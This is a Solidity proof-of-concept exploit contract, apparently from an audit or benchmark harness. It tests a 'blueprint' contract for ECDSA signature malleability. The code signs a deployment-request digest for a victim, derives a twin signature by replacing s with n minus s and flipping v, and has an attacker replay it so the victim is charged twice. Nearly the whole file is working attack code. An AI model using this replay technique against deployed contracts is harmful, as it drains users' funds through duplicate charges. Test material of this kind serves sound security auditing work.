// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9017_L02_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    uint256 private constant SECP256K1_N =
        0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;

    function _setupPayment(address alice) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _twin(bytes memory sig) private pure returns (bytes memory) {
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
        uint256 s2 = SECP256K1_N - uint256(s);
        uint8 v2 = v == 27 ? 28 : 27;
        return abi.encodePacked(r, bytes32(s2), v2);
    }

    function exploit() internal override {
        address alice = vm.addr(PK);
        address attacker = address(0xBEEF);

        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment(alice);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "server";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        bytes memory twin = _twin(sig);

        // Original relayer submission.
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);

        // Malleable twin replay should mint a duplicate request / charge again if vulnerable.
        bytes4 sel = bytes4(keccak256("createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)"));
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(abi.encodeWithSelector(sel, pid, proposal, url, twin));
        assertTrue(ok, "malleable twin replay did not succeed");
    }
}
